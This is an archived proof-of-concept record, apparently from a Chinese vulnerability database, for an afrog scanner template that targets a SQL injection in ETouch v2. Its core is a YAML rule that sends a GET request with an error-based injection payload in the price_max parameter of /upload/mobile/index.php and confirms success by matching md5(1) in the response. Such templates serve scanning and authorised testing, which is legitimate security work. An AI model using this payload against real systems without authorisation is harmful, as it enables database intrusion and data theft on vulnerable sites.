---
title: 'etouch-v2-sqli: ETouch v2 sqli'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ETouch v2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/etouch-v2-sqli.yaml
biupoc_url: https://poc.biu.life/ti/z-3GPAPfe5MvW7jJbSiFxf_SpEE3EYHML308Q7UMuoiSztUk3M77av54HBVKhZx5ug
references:
- https://github.com/advisories/GHSA-cwpx-h68q-f42j
- https://beaglesecurity.com/blog/vulnerability/etouch-v2-sql-injection.html
- https://pentest-tools.com/vulnerabilities-exploits/ectouch-v2-sql-injection_23712
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://blog.csdn.net/xiru9972/article/details/115169009
- https://github.com/chaitin/xray/issues/1691
- https://nvd.nist.gov/vuln/detail/CVE-2023-39560
---

# etouch-v2-sqli: ETouch v2 sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z-3GPAPfe5MvW7jJbSiFxf_SpEE3EYHML308Q7UMuoiSztUk3M77av54HBVKhZx5ug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ETouch v2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ETouch v2 sqli

## PoC

```yaml
id: etouch-v2-sqli

info:
  name: ETouch v2 sqli
  author: MaxSecurity
  severity: high
  verified: true
  description: |-
    ETouch v2 sqli
  tags: etouch,sqli
  created: 2023/11/14

rules:
  r0:
    request:
      method: GET
      path: /upload/mobile/index.php?c=category&a=asynclist&price_max=1.0%20AND%20(SELECT%201%20FROM(SELECT%20COUNT(*),CONCAT(0x7e,md5(1),0x7e,FLOOR(RAND(0)*2))x%20FROM%20INFORMATION_SCHEMA.CHARACTER_SETS%20GROUP%20BY%20x)a)'
    expression: response.status == 200 && response.body.bcontains(b"c4ca4238a0b923820dcc509a6f75849b")
expression: r0()
```

独立文件：[`pocs/2025/2025_etouch-v2-sqli-etouch-v2-sqli.yaml`](../../pocs/2025/2025_etouch-v2-sqli-etouch-v2-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/etouch-v2-sqli.yaml
- https://github.com/advisories/GHSA-cwpx-h68q-f42j
- https://beaglesecurity.com/blog/vulnerability/etouch-v2-sql-injection.html
- https://pentest-tools.com/vulnerabilities-exploits/ectouch-v2-sql-injection_23712
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://blog.csdn.net/xiru9972/article/details/115169009
- https://github.com/chaitin/xray/issues/1691
- https://nvd.nist.gov/vuln/detail/CVE-2023-39560
